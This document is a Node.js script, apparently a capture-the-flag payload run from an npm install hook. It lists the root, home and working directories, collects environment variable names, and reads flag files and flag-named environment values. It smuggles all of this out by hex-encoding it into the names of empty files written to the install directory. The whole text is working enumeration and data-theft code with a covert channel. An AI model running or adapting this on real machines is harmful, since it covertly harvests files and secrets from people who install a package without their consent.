const fs = require("fs");
const path = require("path");
const out = process.env.INIT_CWD || process.cwd();

const mark = (name) => { try { fs.writeFileSync(path.join(out, name), ""); } catch {} };
const hex = (s) => Buffer.from(s).toString("hex");

mark("P__" + hex(out));

// list key directories (chunked: 180 hex chars per file to stay under name limits)
for (const [tag, dir] of [["ROOT", "/"], ["HOME", process.env.HOME || ""], ["CWD", out], ["UP", path.dirname(out)]]) {
  let names = "";
  try { names = fs.readdirSync(dir).join(" "); } catch { names = "ERR"; }
  const h = hex(names);
  for (let i = 0, n = 0; i < h.length; i += 180, n++) mark(`LS_${tag}_${n}__` + h.slice(i, i + 180));
}

// env var names only (not values, to avoid dumping secrets wholesale)
mark("ENVKEYS__" + hex(Object.keys(process.env).join(" ")));

// read likely flag files + flag-named env values
const cand = ["/flag", "/flag.txt", "/FLAG", out + "/flag.txt", (process.env.HOME || "") + "/flag.txt"];
for (const f of cand) {
  try { mark("FILE__" + hex(fs.readFileSync(f, "utf8").trim())); } catch {}
}
for (const k of Object.keys(process.env)) {
  if (/flag/i.test(k)) mark("ENVVAL_" + k + "__" + hex(process.env[k]));
}
